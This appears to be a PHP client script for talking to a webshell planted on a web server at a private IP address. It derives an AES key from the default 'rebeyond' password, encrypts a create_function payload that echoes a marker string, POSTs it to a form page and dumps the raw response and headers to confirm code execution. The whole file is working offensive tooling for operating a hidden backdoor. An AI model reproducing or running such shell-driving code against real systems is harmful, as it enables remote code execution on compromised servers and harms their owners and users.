<?php
// 诊断：直接打壳并 dump 原始响应
$url = "http://192.168.142.137:8085/a_round2_form.php";
$key = substr(md5("rebeyond"), 0, 16);
$zeroIV = str_repeat(chr(0), 16);
$plain = "create_function|echo 'PONGKABA2OK';";
$enc = base64_encode(openssl_encrypt($plain, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $zeroIV));
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => "Content-Type: application/x-www-form-urlencoded; charset=UTF-8\r\n",
    "content" => "d=" . urlencode($enc),
    "timeout" => 15,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
var_dump(strlen((string)$resp));
var_export(substr((string)$resp, 0, 300));
echo "\n---HEADERS---\n";
foreach ($http_response_header ?? array() as $h) { echo $h, "\n"; }
